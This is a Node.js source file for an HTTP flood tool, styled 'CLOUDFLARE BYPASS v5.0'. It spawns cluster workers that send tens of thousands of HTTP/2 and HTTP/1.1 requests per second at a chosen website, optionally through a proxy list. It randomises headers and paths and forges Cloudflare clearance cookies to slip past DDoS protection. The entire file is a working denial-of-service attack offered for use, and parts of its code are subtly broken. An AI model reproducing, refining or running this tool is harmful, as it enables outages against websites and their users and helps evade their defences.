const net = require('net');
const tls = require('tls');
const cluster = require('cluster');
const crypto = require('crypto');
const fs = require('fs');

// Parse arguments
if (process.argv.length < 6) {
    console.log('Usage: node cfvBypass_60K.js <host> <time> <rate> <threads> [proxy.txt]');
    console.log('Example: node cfvBypass_60K.js https://example.com 60 60000 16 proxies.txt');
    process.exit(1);
}

const ARGS = {
    target: process.argv[2],
    time: parseInt(process.argv[3]) || 60,
    rate: parseInt(process.argv[4]) || 60000,
    threads: parseInt(process.argv[5]) || 16,
    proxyFile: process.argv[6]
};

// Parse target URL
let targetUrl;
let targetHost;
let targetPort = 443;
let targetProtocol = 'https';
try {
    targetUrl = new URL(ARGS.target);
    targetHost = targetUrl.hostname;
    targetProtocol = targetUrl.protocol.replace(':', '');
    if (targetUrl.port) targetPort = parseInt(targetUrl.port);
    else if (targetProtocol === 'http') targetPort = 80;
    else targetPort = 443;
} catch (e) {
    console.error('Invalid target URL');
    process.exit(1);
}

// Load proxies
let PROXIES = [];
if (ARGS.proxyFile && fs.existsSync(ARGS.proxyFile)) {
    try {
        const content = fs.readFileSync(ARGS.proxyFile, 'utf-8');
        PROXIES = content.split(/\r?\n/)
            .map(line => line.trim())
            .filter(line => line && !line.startsWith('#') && line.includes(':'));
        console.log(`[+] Loaded ${PROXIES.length} proxies`);
    } catch (e) {
        console.error('[!] Could not read proxy file');
    }
}

let proxyIndex = 0;

// Global request counter
let globalRequestCount = 0;

// Connection pool with optimized management
const connectionPool = {
    direct: [],
    proxies: new Map(),
    maxSize: 200,
    
    getDirect() {
        for (let i = 0; i < this.direct.length; i++) {
            const socket = this.direct[i];
            if (!socket.destroyed && socket.writable) {
                // Move to end to balance usage
                this.direct.splice(i, 1);
                this.direct.push(socket);
                return socket;
            }
        }
        return null;
    },
    
    addDirect(socket) {
        if (this.direct.length < this.maxSize) {
            this.direct.push(socket);
            return true;
        }
        try { socket.destroy(); } catch (e) {}
        return false;
    },
    
    getProxy(proxy) {
        if (this.proxies.has(proxy)) {
            const pool = this.proxies.get(proxy);
            for (let i = 0; i < pool.length; i++) {
                const socket = pool[i];
                if (!socket.destroyed && socket.writable) {
                    pool.splice(i, 1);
                    pool.push(socket);
                    return socket;
                }
            }
        }
        return null;
    },
    
    addProxy(proxy, socket) {
        if (!this.proxies.has(proxy)) {
            this.proxies.set(proxy, []);
        }
        const pool = this.proxies.get(proxy);
        if (pool.length < this.maxSize) {
            pool.push(socket);
            return true;
        }
        try { socket.destroy(); } catch (e) {}
        return false;
    },
    
    cleanup() {
        this.direct = this.direct.filter(s => !s.destroyed && s.writable);
        this.proxies.forEach((pool, proxy) => {
            this.proxies.set(proxy, pool.filter(s => !s.destroyed && s.writable));
        });
    },
    
    clear() {
        this.direct.forEach(socket => {
            try { socket.destroy(); } catch (e) {}
        });
        this.direct = [];
        this.proxies.forEach(pool => {
            pool.forEach(socket => {
                try { socket.destroy(); } catch (e) {}
            });
        });
        this.proxies.clear();
    }
};

// Utility functions
function rand(arr) {
    return arr[Math.floor(Math.random() * arr.length)];
}

function randomString(len) {
    return crypto.randomBytes(len).toString('hex').substring(0, len);
}

function randomInt(min, max) {
    return Math.floor(Math.random() * (max - min + 1)) + min;
}

// Enhanced User Agents
const USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
];

const ACCEPT_LANGUAGES = ['en-US,en;q=0.9', 'en-GB,en;q=0.9', 'en-US,en;q=0.8'];
const ACCEPT_HEADERS = ['text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'];
const SEC_FETCH_DEST = ['document', 'empty', 'script'];
const SEC_FETCH_MODE = ['navigate', 'cors', 'no-cors'];
const SEC_FETCH_SITE = ['none', 'same-origin', 'cross-site'];
const SEC_FETCH_USER = ['?1', '?0'];

const TLS_OPTIONS = {
    minVersion: 'TLSv1.2',
    maxVersion: 'TLSv1.3',
    ciphers: 'TLS_AES_128_GCM_SHA256:TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:ECDHE-RSA-AES128-GCM-SHA256:ECDHE-RSA-AES256-GCM-SHA384',
    honorCipherOrder: true,
    rejectUnauthorized: false,
    servername: targetHost,
    ALPNProtocols: ['h2', 'http/1.1']
};

function getProxy() {
    if (PROXIES.length === 0) return null;
    return PROXIES[proxyIndex++ % PROXIES.length];
}

function generateCookie() {
    return `_cfuvid=${randomString(32)}; cf_clearance=${randomString(32)}; __cf_bm=${randomString(32)}`;
}

// Proper HTTP/2 HPACK header encoding
function encodeHeader(name, value) {
    const nameBuf = Buffer.from(name);
    const valueBuf = Buffer.from(value);
    let result = Buffer.alloc(0);
    
    // Literal header with incremental indexing
    result = Buffer.concat([result, Buffer.from([0x40])]);
    
    // Name
    if (nameBuf.length < 128) {
        result = Buffer.concat([result, Buffer.from([nameBuf.length])]);
    } else {
        result = Buffer.concat([result, Buffer.from([0x80 | (nameBuf.length >> 8), nameBuf.length & 0xFF])]);
    }
    result = Buffer.concat([result, nameBuf]);
    
    // Value
    if (valueBuf.length < 128) {
        result = Buffer.concat([result, Buffer.from([valueBuf.length])]);
    } else {
        result = Buffer.concat([result, Buffer.from([0x80 | (valueBuf.length >> 8), valueBuf.length & 0xFF])]);
    }
    result = Buffer.concat([result, valueBuf]);
    
    return result;
}

function generateHTTP2HeaderBlock(path) {
    let blocks = [];
    
    // Static indexed headers
    blocks.push(Buffer.from([0x82])); // :method GET
    blocks.push(Buffer.from([0x87])); // :path (will override)
    blocks.push(Buffer.from([0x85])); // :scheme https
    blocks.push(Buffer.from([0x86])); // :authority (will override)
    
    // Override :path
    blocks.push(encodeHeader(':path', path));
    
    // Override :authority
    blocks.push(encodeHeader(':authority', targetHost));
    
    // Regular headers
    blocks.push(encodeHeader('user-agent', rand(USER_AGENTS)));
    blocks.push(encodeHeader('accept', rand(ACCEPT_HEADERS)));
    blocks.push(encodeHeader('accept-language', rand(ACCEPT_LANGUAGES)));
    blocks.push(encodeHeader('accept-encoding', 'gzip, deflate, br'));
    blocks.push(encodeHeader('cookie', generateCookie()));
    blocks.push(encodeHeader('sec-fetch-dest', rand(SEC_FETCH_DEST)));
    blocks.push(encodeHeader('sec-fetch-mode', rand(SEC_FETCH_MODE)));
    blocks.push(encodeHeader('sec-fetch-site', rand(SEC_FETCH_SITE)));
    blocks.push(encodeHeader('sec-fetch-user', rand(SEC_FETCH_USER)));
    blocks.push(encodeHeader('cache-control', 'no-cache'));
    
    // Optional headers
    if (Math.random() > 0.5) {
        blocks.push(encodeHeader('dnt', '1'));
    }
    
    return Buffer.concat(blocks);
}

function generateHTTP2SettingsFrame() {
    const payload = Buffer.alloc(18);
    payload.writeUInt16BE(0x1, 0);
    payload.writeUInt32BE(65536, 2);
    payload.writeUInt16BE(0x2, 6);
    payload.writeUInt32BE(0, 8);
    payload.writeUInt16BE(0x3, 10);
    payload.writeUInt32BE(1000, 12);
    payload.writeUInt16BE(0x4, 14);
    payload.writeUInt32BE(65535, 16);
    
    const frame = Buffer.alloc(9 + payload.length);
    frame.writeUInt32BE(payload.length, 0);
    frame.writeUInt8(0x4, 3);
    frame.writeUInt8(0x0, 4);
    frame.writeUInt32BE(0x0, 5);
    payload.copy(frame, 9);
    
    return frame;
}

function generateHTTP2HeadersFrame(streamId, headerBlock) {
    const frame = Buffer.alloc(9 + headerBlock.length);
    frame.writeUInt32BE(headerBlock.length, 0);
    frame.writeUInt8(0x1, 3);
    frame.writeUInt8(0x5, 4); // END_HEADERS | END_STREAM
    frame.writeUInt32BE(streamId, 5);
    headerBlock.copy(frame, 9);
    
    return frame;
}

// Stream counter per worker
let streamIdCounter = 1;

function sendHTTP2Request(socket) {
    try {
        if (!socket || socket.destroyed || !socket.writable) {
            return false;
        }
        
        const path = targetUrl.pathname || '/';
        const paths = [
            path,
            `${path}?id=${randomString(8)}&t=${Date.now()}`,
            `${path}?q=${randomString(10)}&page=${randomInt(1, 100)}`,
            `${path}?search=${randomString(12)}&sort=${randomString(6)}`,
            `${path}?v=${randomInt(100000, 999999)}`
        ];
        const randomPath = rand(paths);
        
        const headerBlock = generateHTTP2HeaderBlock(randomPath);
        const frame = generateHTTP2HeadersFrame(streamIdCounter, headerBlock);
        
        socket.write(frame);
        
        streamIdCounter += 2;
        if (streamIdCounter > 2147483647) {
            streamIdCounter = 1;
        }
        
        globalRequestCount++;
        
        if (process.send) {
            process.send({ type: 'request', count: 1 });
        }
        
        return true;
    } catch (e) {
        return false;
    }
}

function attackDirectHTTP2() {
    const socket = connectionPool.getDirect();
    
    if (socket) {
        const requests = Math.min(20, Math.floor(ARGS.rate / 100));
        for (let i = 0; i < requests; i++) {
            sendHTTP2Request(socket);
        }
        return;
    }
    
    const newSocket = new net.Socket();
    newSocket.setTimeout(4000);
    newSocket.setNoDelay(true);
    newSocket.setKeepAlive(true, 500);
    
    const cleanup = () => {
        try { newSocket.destroy(); } catch (e) {}
    };
    
    newSocket.connect(targetPort, targetHost, () => {
        try {
            const tlsSocket = tls.connect({
                socket: newSocket,
                ...TLS_OPTIONS
            }, () => {
                const preface = 'PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n';
                tlsSocket.write(preface);
                
                tlsSocket.write(generateHTTP2SettingsFrame());
                
                if (!connectionPool.addDirect(tlsSocket)) {
                    cleanup();
                    return;
                }
                
                const initialRequests = Math.min(25, Math.floor(ARGS.rate / 80));
                for (let i = 0; i < initialRequests; i++) {
                    sendHTTP2Request(tlsSocket);
                }
            });
            
            tlsSocket.on('error', cleanup);
            tlsSocket.on('timeout', cleanup);
            tlsSocket.on('close', () => {
                const idx = connectionPool.direct.indexOf(tlsSocket);
                if (idx > -1) {
                    connectionPool.direct.splice(idx, 1);
                }
            });
        } catch (e) {
            cleanup();
        }
    });
    
    newSocket.on('error', cleanup);
    newSocket.on('timeout', cleanup);
}

function attackProxyHTTP2() {
    const proxy = getProxy();
    if (!proxy) {
        attackDirectHTTP2();
        return;
    }
    
    const socket = connectionPool.getProxy(proxy);
    
    if (socket) {
        const requests = Math.min(15, Math.floor(ARGS.rate / 120));
        for (let i = 0; i < requests; i++) {
            sendHTTP2Request(socket);
        }
        return;
    }
    
    const [proxyHost, proxyPort] = proxy.split(':');
    const newSocket = new net.Socket();
    newSocket.setTimeout(6000);
    newSocket.setNoDelay(true);
    newSocket.setKeepAlive(true, 500);
    
    const cleanup = () => {
        try { newSocket.destroy(); } catch (e) {}
    };
    
    newSocket.connect(parseInt(proxyPort), proxyHost, () => {
        try {
            const connect = `CONNECT ${targetHost}:${targetPort} HTTP/1.1\r\nHost: ${targetHost}\r\nUser-Agent: ${rand(USER_AGENTS)}\r\n\r\n`;
            newSocket.write(connect);
        } catch (e) {
            cleanup();
        }
    });
    
    let buffer = '';
    newSocket.on('data', (data) => {
        buffer += data.toString();
        if (buffer.includes('\r\n\r\n')) {
            if (buffer.includes('200') && !buffer.includes('407')) {
                try {
                    const tlsSocket = tls.connect({
                        socket: newSocket,
                        ...TLS_OPTIONS
                    }, () => {
                        const preface = 'PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n';
                        tlsSocket.write(preface);
                        
                        tlsSocket.write(generateHTTP2SettingsFrame());
                        
                        if (!connectionPool.addProxy(proxy, tlsSocket)) {
                            cleanup();
                            return;
                        }
                        
                        const initialRequests = Math.min(20, Math.floor(ARGS.rate / 100));
                        for (let i = 0; i < initialRequests; i++) {
                            sendHTTP2Request(tlsSocket);
                        }
                    });
                    
                    tlsSocket.on('error', cleanup);
                    tlsSocket.on('timeout', cleanup);
                    tlsSocket.on('close', () => {
                        if (connectionPool.proxies.has(proxy)) {
                            const pool = this.proxies.get(proxy);
                            const idx = pool.indexOf(tlsSocket);
                            if (idx > -1) {
                                pool.splice(idx, 1);
                            }
                        }
                    });
                } catch (e) {
                    cleanup();
                }
            } else {
                cleanup();
            }
        }
    });
    
    newSocket.on('error', cleanup);
    newSocket.on('timeout', cleanup);
}

// Master process
if (cluster.isMaster) {
    console.log(`\n╔════════════════════════════════════════════════════════════════════╗
║      CLOUDFLARE BYPASS v5.0 - HIGH RQS MODE (60K+)          ║
╚════════════════════════════════════════════════════════════════════╝
Target: ${targetHost}:${targetPort} (${targetProtocol})
Threads: ${ARGS.threads}
Duration: ${ARGS.time}s
Target RPS: ${ARGS.rate} req/sec
Proxies: ${PROXIES.length || 'None'}
Mode: HTTP/2 Ultra High Performance
╔════════════════════════════════════════════════════════════════════╗
`);
    
    for (let i = 0; i < ARGS.threads; i++) {
        cluster.fork();
    }
    
    let totalReqs = 0;
    let startTime = Date.now();
    let lastTime = startTime;
    let lastCount = 0;
    
    const statsInterval = setInterval(() => {
        const now = Date.now();
        const elapsed = (now - startTime) / 1000;
        const avgRps = elapsed > 0 ? Math.round(totalReqs / elapsed) : 0;
        
        const delta = (now - lastTime) / 1000;
        const curRps = delta > 0 ? Math.round((totalReqs - lastCount) / delta) : 0;
        
        const bypassRate = ARGS.rate > 0 ? Math.min(((curRps / ARGS.rate) * 100), 100).toFixed(1) : '0.0';
        
        console.log(`[+] Requests: ${totalReqs.toLocaleString()} | RPS: ${curRps.toLocaleString()} | Avg: ${avgRps.toLocaleString()} | Bypass Rate: ${bypassRate}% | Workers: ${Object.keys(cluster.workers || {}).length}`);
        
        lastTime = now;
        lastCount = totalReqs;
    }, 1000);
    
    cluster.on('message', (worker, msg) => {
        if (msg && msg.type === 'request') {
            totalReqs += msg.count || 1;
        }
    });
    
    cluster.on('exit', (worker) => {
        if (!worker.exitedAfterDisconnect) {
            cluster.fork();
        }
    });
    
    setTimeout(() => {
        clearInterval(statsInterval);
        console.log('\n[+] Attack completed');
        console.log(`[+] Total Requests: ${totalReqs.toLocaleString()}`);
        console.log(`[+] Average RPS: ${Math.round(totalReqs / ARGS.time).toLocaleString()}`);
        
        connectionPool.clear();
        Object.values(cluster.workers || {}).forEach(w => w.disconnect());
        setTimeout(() => process.exit(0), 500);
    }, ARGS.time * 1000);
    
} else {
    const useProxy = PROXIES.length > 0;
    
    const attackLoop = () => {
        const useHTTP2 = Math.random() > 0.15; // 85% HTTP/2
        
        if (useHTTP2) {
            const iterations = Math.max(10, Math.floor(ARGS.rate / 200));
            
            for (let i = 0; i < iterations; i++) {
                if (useProxy) {
                    attackProxyHTTP2();
                } else {
                    attackDirectHTTP2();
                }
            }
        } else {
            // Fallback to simple HTTP/1.1
            for (let i = 0; i < 5; i++) {
                const socket = new net.Socket();
                socket.setTimeout(2000);
                socket.setNoDelay(true);
                
                const cleanup = () => {
                    try { socket.destroy(); } catch (e) {}
                };
                
                socket.connect(targetPort, targetHost, () => {
                    try {
                        if (targetProtocol === 'https') {
                            const tlsSocket = tls.connect({
                                socket: socket,
                                ...TLS_OPTIONS
                            }, () => {
                                const path = targetUrl.pathname || '/';
                                const request = `GET ${path}?${randomString(8)}=${Date.now()} HTTP/1.1\r\nHost: ${targetHost}\r\nUser-Agent: ${rand(USER_AGENTS)}\r\nConnection: close\r\n\r\n`;
                                tlsSocket.write(request);
                                globalRequestCount++;
                                
                                if (process.send) {
                                    process.send({ type: 'request', count: 1 });
                                }
                            });
                            tlsSocket.on('error', cleanup);
                            tlsSocket.on('timeout', cleanup);
                        }
                    } catch (e) {
                        cleanup();
                    }
                });
                
                socket.on('error', cleanup);
                socket.on('timeout', cleanup);
            }
        }
        
        setImmediate(attackLoop);
    };
    
    setInterval(() => {
        connectionPool.cleanup();
    }, 15000);
    
    attackLoop();
    
    process.on('disconnect', () => {
        connectionPool.clear();
        process.exit(0);
    });
    process.on('uncaughtException', () => {});
    process.on('unhandledRejection', () => {});
}

process.on('SIGINT', () => {
    console.log('\n[!] Stopping...');
    connectionPool.clear();
    process.exit(0);
});